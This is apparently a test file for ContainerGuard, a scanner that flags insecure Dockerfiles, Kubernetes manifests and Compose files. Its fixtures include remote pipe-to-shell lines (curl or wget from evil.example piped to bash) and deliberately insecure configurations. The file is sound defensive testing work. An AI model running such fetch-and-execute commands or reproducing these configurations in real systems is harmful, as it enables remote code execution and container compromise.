import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import { detectFormat, parseDockerfile, parseYamlDocuments } from '../src/parser.mjs';
import {
  auditContainerConfig,
  shouldFailGate,
  formatMarkdownReport,
  PRESETS,
} from '../src/analyzer.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT = path.resolve(__dirname, '..');

function ruleIds(res) {
  return new Set(res.findings.map((f) => f.ruleId));
}

test('1. detectFormat accurately distinguishes Dockerfile, Kubernetes YAML, and Docker Compose', () => {
  assert.equal(detectFormat(PRESETS.leakyDockerfile.content, 'Dockerfile'), 'dockerfile');
  assert.equal(detectFormat(PRESETS.insecureK8s.content, 'deploy.yaml'), 'k8s');
  assert.equal(detectFormat(PRESETS.exposedCompose.content, 'docker-compose.yml'), 'compose');
});

test('2. parseDockerfile handles line continuations and preserves exact start line numbers', () => {
  const df = [
    '# comment',
    'FROM node:22.12-alpine AS builder',
    'RUN apt-get update && \\',
    '    apt-get install -y curl',
    'USER 10001',
  ].join('\n');
  const parsed = parseDockerfile(df);
  assert.equal(parsed.stages.length, 1);
  assert.equal(parsed.stages[0].alias, 'builder');
  const runInst = parsed.stages[0].instructions.find((i) => i.cmd === 'RUN');
  assert.equal(runInst.line, 3);
  assert.match(runInst.args, /apt-get update && apt-get install -y curl/);
});

test('3. DK001 flags missing non-root USER in final stage (and explicit USER root / 0)', () => {
  const r1 = auditContainerConfig('FROM node:22.12-alpine\nCMD ["node", "index.js"]\n');
  assert.ok(ruleIds(r1).has('DK001'));
  const r2 = auditContainerConfig('FROM node:22.12-alpine\nUSER 0:0\nCMD ["node", "index.js"]\n');
  assert.ok(ruleIds(r2).has('DK001'));
});

test('4. Multi-stage DK001: USER in earlier builder stage MUST NOT fool final runtime stage check', () => {
  const df = `
FROM node:22.12-alpine AS builder
USER 10001
WORKDIR /app
RUN echo build

FROM node:22.12-alpine AS runtime
WORKDIR /app
COPY --from=builder /app /app
HEALTHCHECK CMD true
CMD ["node", "app.js"]
`;
  const res = auditContainerConfig(df);
  assert.ok(ruleIds(res).has('DK001'), 'Final stage without USER must still trigger DK001');
  assert.equal(res.stages, 2);
});

test('5. DK002 flags :latest and untagged images while allowing pinned tags, digests, scratch, and stage aliases', () => {
  const bad = auditContainerConfig('FROM ubuntu:latest\nFROM python\nUSER 1000\nHEALTHCHECK CMD true\n');
  const dk2 = bad.findings.filter((f) => f.ruleId === 'DK002');
  assert.equal(dk2.length, 2);

  const ok = auditContainerConfig(`
FROM golang:1.23.4-alpine AS builder
RUN echo ok
FROM builder AS mid
FROM scratch
USER 10001
HEALTHCHECK CMD ["/app"]
`);
  assert.ok(!ruleIds(ok).has('DK002'));
});

test('6. DK003 catches curl | sh and wget | bash remote pipe-to-shell', () => {
  const res = auditContainerConfig(`
FROM alpine:3.20
RUN curl -fsSL https://evil.example/install.sh | bash
RUN wget -qO- https://evil.example/a.sh | sh
USER 10001
HEALTHCHECK CMD true
`);
  const dk3 = res.findings.filter((f) => f.ruleId === 'DK003');
  assert.equal(dk3.length, 2);
});

test('7. DK004 catches hardcoded secrets in ENV and ARG while ignoring placeholders', () => {
  const res = auditContainerConfig(`
ARG AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLE
FROM node:22.12-alpine
ENV API_KEY=sk_live_abc123456789
ENV SAFE_TOKEN=\${RUNTIME_TOKEN}
ENV EMPTY_SECRET=
USER 10001
HEALTHCHECK CMD true
`);
  const dk4 = res.findings.filter((f) => f.ruleId === 'DK004');
  assert.equal(dk4.length, 2);
});

test('8. DK005 flags apt-get without --no-install-recommends or list cleanup, and apk add without --no-cache', () => {
  const bad = auditContainerConfig(`
FROM debian:12.8-slim
RUN apt-get update && apt-get install -y curl
RUN apk add git
USER 10001
HEALTHCHECK CMD true
`);
  const dk5 = bad.findings.filter((f) => f.ruleId === 'DK005');
  assert.equal(dk5.length, 2);

  const good = auditContainerConfig(`
FROM debian:12.8-slim
RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates && rm -rf /var/lib/apt/lists/*
RUN apk add --no-cache ca-certificates
USER 10001
HEALTHCHECK CMD true
`);
  assert.ok(!ruleIds(good).has('DK005'));
});

test('9. DK006 flags ADD used instead of COPY', () => {
  const res = auditContainerConfig('FROM alpine:3.20\nADD app.tar.gz /app/\nUSER 10001\nHEALTHCHECK CMD true\n');
  assert.ok(ruleIds(res).has('DK006'));
});

test('10. DK007 flags COPY . . occurring before npm install / pip install (layer cache bust)', () => {
  const bad = auditContainerConfig(`
FROM node:22.12-alpine
WORKDIR /app
COPY . .
RUN npm ci
USER 10001
HEALTHCHECK CMD true
`);
  assert.ok(ruleIds(bad).has('DK007'));

  const good = auditContainerConfig(`
FROM node:22.12-alpine
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
USER 10001
HEALTHCHECK CMD true
`);
  assert.ok(!ruleIds(good).has('DK007'));
});

test('11. DK008 flags missing HEALTHCHECK or HEALTHCHECK NONE in final stage', () => {
  const r1 = auditContainerConfig('FROM alpine:3.20\nUSER 10001\nCMD ["sh"]\n');
  assert.ok(ruleIds(r1).has('DK008'));
  const r2 = auditContainerConfig('FROM alpine:3.20\nUSER 10001\nHEALTHCHECK NONE\nCMD ["sh"]\n');
  assert.ok(ruleIds(r2).has('DK008'));
});

test('12. DK009 flags chmod 777 and installing sudo', () => {
  const res = auditContainerConfig(`
FROM debian:12.8-slim
RUN apt-get update && apt-get install -y --no-install-recommends sudo && rm -rf /var/lib/apt/lists/*
RUN chmod -R 777 /app
USER 10001
HEALTHCHECK CMD true
`);
  const dk9 = res.findings.filter((f) => f.ruleId === 'DK009');
  assert.equal(dk9.length, 2);
});

test('13. DK010 flags single-stage build with build-essential/compiler tooling', () => {
  const res = auditContainerConfig(`
FROM debian:12.8-slim
RUN apt-get update && apt-get install -y --no-install-recommends build-essential && rm -rf /var/lib/apt/lists/*
USER 10001
HEALTHCHECK CMD true
`);
  assert.ok(ruleIds(res).has('DK010'));
});

test('14. Leaky Dockerfile preset triggers all 10 Dockerfile rules (DK001-DK010)', () => {
  const res = auditContainerConfig(PRESETS.leakyDockerfile.content, { type: 'dockerfile' });
  const ids = ruleIds(res);
  for (let i = 1; i <= 10; i += 1) {
    const id = `DK${String(i).padStart(3, '0')}`;
    assert.ok(ids.has(id), `Expected leaky preset to trigger ${id}`);
  }
  assert.equal(res.score, 0);
  assert.equal(res.grade, 'F');
});

test('15. Hardened multi-stage Dockerfile preset achieves ZERO findings (Score 100, Grade A)', () => {
  const res = auditContainerConfig(PRESETS.hardenedDockerfile.content, { type: 'dockerfile' });
  assert.equal(res.findings.length, 0, `Expected 0 findings, got ${JSON.stringify(res.findings)}`);
  assert.equal(res.score, 100);
  assert.equal(res.grade, 'A');
});

test('16. K8S001 flags privileged: true and allowPrivilegeEscalation: true', () => {
  const res = auditContainerConfig(PRESETS.insecureK8s.content, { type: 'k8s' });
  const k1 = res.findings.filter((f) => f.ruleId === 'K8S001');
  assert.equal(k1.length, 2);
});

test('17. K8S002 flags hostNetwork/hostPID/hostIPC and /var/run/docker.sock mounts', () => {
  const res = auditContainerConfig(PRESETS.insecureK8s.content, { type: 'k8s' });
  const k2 = res.findings.filter((f) => f.ruleId === 'K8S002');
  assert.equal(k2.length, 2);
});

test('18. K8S003-K8S007 catch missing securityContext hardening, resources, unpinned image, plaintext env secret, and missing probes', () => {
  const res = auditContainerConfig(PRESETS.insecureK8s.content, { type: 'k8s' });
  const ids = ruleIds(res);
  for (const id of ['K8S003', 'K8S004', 'K8S005', 'K8S006', 'K8S007']) {
    assert.ok(ids.has(id), `Expected insecure K8s preset to trigger ${id}`);
  }
});

test('19. Hardened Kubernetes Deployment achieves ZERO findings (Score 100, Grade A)', () => {
  const k8s = `
apiVersion: apps/v1
kind: Deployment
metadata:
  name: hardened-api
spec:
  template:
    spec:
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
      containers:
        - name: api
          image: ghcr.io/org/api:1.2.3
          securityContext:
            privileged: false
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          env:
            - name: DATABASE_PASSWORD
              valueFrom:
                secretKeyRef:
                  name: db-creds
                  key: password
          resources:
            requests:
              cpu: "100m"
              memory: "128Mi"
            limits:
              cpu: "500m"
              memory: "512Mi"
          livenessProbe:
            httpGet:
              path: /healthz
              port: 8080
          readinessProbe:
            httpGet:
              path: /readyz
              port: 8080
`;
  const res = auditContainerConfig(k8s, { type: 'k8s' });
  assert.equal(res.findings.length, 0, `Expected 0 findings, got ${JSON.stringify(res.findings)}`);
  assert.equal(res.score, 100);
  assert.equal(res.grade, 'A');
});

test('20. Multi-document YAML (`---`) audits all Kubernetes workloads cleanly', () => {
  const multi = `
apiVersion: v1
kind: ConfigMap
metadata:
  name: app-cfg
data:
  MODE: prod
---
apiVersion: v1
kind: Pod
metadata:
  name: debug-pod
spec:
  hostPID: true
  containers:
    - name: shell
      image: alpine:latest
`;
  const docs = parseYamlDocuments(multi);
  assert.equal(docs.length, 2);
  const res = auditContainerConfig(multi, { type: 'k8s' });
  assert.equal(res.stages, 1);
  assert.ok(ruleIds(res).has('K8S002'));
  assert.ok(ruleIds(res).has('K8S005'));
});

test('21. K8S008 flags Compose DB/cache ports exposed on 0.0.0.0 (explicit or unqualified)', () => {
  const res = auditContainerConfig(PRESETS.exposedCompose.content, { type: 'compose' });
  const ids = ruleIds(res);
  for (const id of ['K8S001', 'K8S002', 'K8S003', 'K8S004', 'K8S005', 'K8S006', 'K8S007', 'K8S008']) {
    assert.ok(ids.has(id), `Expected exposed Compose preset to trigger ${id}`);
  }
});

test('22. Hardened Docker Compose with 127.0.0.1 binding & ${VAR} secret achieves ZERO findings (Score 100, Grade A)', () => {
  const compose = `
services:
  postgres:
    image: postgres:16.6-alpine
    user: "70:70"
    read_only: true
    cap_drop: ["ALL"]
    ports:
      - "127.0.0.1:5432:5432"
    environment:
      POSTGRES_PASSWORD: \${POSTGRES_PASSWORD}
    deploy:
      resources:
        limits:
          cpus: "1.0"
          memory: 512M
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U postgres"]
      interval: 15s
`;
  const res = auditContainerConfig(compose, { type: 'compose' });
  assert.equal(res.findings.length, 0, `Expected 0 findings, got ${JSON.stringify(res.findings)}`);
  assert.equal(res.score, 100);
  assert.equal(res.grade, 'A');
});

test('23. shouldFailGate respects severity thresholds accurately', () => {
  const medOnly = auditContainerConfig('FROM alpine:3.20\nUSER 10001\nCMD ["sh"]\n'); // DK008 (medium)
  assert.equal(shouldFailGate(medOnly, 'critical'), false);
  assert.equal(shouldFailGate(medOnly, 'high'), false);
  assert.equal(shouldFailGate(medOnly, 'medium'), true);
});

test('24. formatMarkdownReport generates structured table and hardened patch', () => {
  const res = auditContainerConfig(PRESETS.leakyDockerfile.content, { fileName: 'Dockerfile' });
  const md = formatMarkdownReport(res);
  assert.match(md, /ContainerGuard Security & Layer Audit Report/);
  assert.match(md, /DK001/);
  assert.match(md, /Recommended Hardened Patch/);
  assert.match(md, /USER 10001:10001/);
});

test('25. CLI returns exit code 2 when --fail-on threshold breached and exit code 0 on hardened config', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'containerguard-cli-'));
  try {
    const badFile = path.join(tmpDir, 'Dockerfile.bad');
    const goodFile = path.join(tmpDir, 'Dockerfile.good');
    fs.writeFileSync(badFile, PRESETS.leakyDockerfile.content, 'utf8');
    fs.writeFileSync(goodFile, PRESETS.hardenedDockerfile.content, 'utf8');

    const badRun = spawnSync(
      process.execPath,
      [path.join(ROOT, 'bin', 'containerguard.mjs'), 'audit', badFile, '--fail-on', 'high', '--json'],
      { encoding: 'utf8' }
    );
    assert.equal(badRun.status, 2);
    const parsedBad = JSON.parse(badRun.stdout);
    assert.ok(parsedBad.summary.critical >= 3);

    const goodRun = spawnSync(
      process.execPath,
      [path.join(ROOT, 'bin', 'containerguard.mjs'), 'audit', goodFile, '--fail-on', 'high', '--md'],
      { encoding: 'utf8' }
    );
    assert.equal(goodRun.status, 0);
    assert.match(goodRun.stdout, /100\/100 \(Grade A\)/);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('26. docs/assets/*.mjs matches src/*.mjs byte-for-byte', () => {
  for (const file of ['parser.mjs', 'analyzer.mjs']) {
    const srcBuf = fs.readFileSync(path.join(ROOT, 'src', file), 'utf8');
    const docBuf = fs.readFileSync(path.join(ROOT, 'docs', 'assets', file), 'utf8');
    assert.equal(docBuf, srcBuf, `docs/assets/${file} must stay synced with src/${file}`);
  }
});

test('27. docs/index.html has zero external CDNs, zero outbound fetch(), and valid inline ESM syntax', () => {
  const html = fs.readFileSync(path.join(ROOT, 'docs', 'index.html'), 'utf8');
  assert.doesNotMatch(html, /<script[^>]+src=["']https?:\/\//i, 'No external script CDNs allowed');
  assert.doesNotMatch(html, /<link[^>]+href=["']https?:\/\//i, 'No external stylesheet CDNs allowed');
  assert.doesNotMatch(html, /\bfetch\s*\(/, 'No outbound fetch() allowed in offline browser workbench');
  const m = html.match(/<script type="module">([\s\S]*?)<\/script>/);
  assert.ok(m, 'Missing inline module script');
  const tmpJs = path.join(os.tmpdir(), `containerguard_syntax_${process.pid}.mjs`);
  fs.writeFileSync(tmpJs, m[1], 'utf8');
  try {
    execFileSync(process.execPath, ['--check', tmpJs]);
  } finally {
    fs.rmSync(tmpJs, { force: true });
  }
});
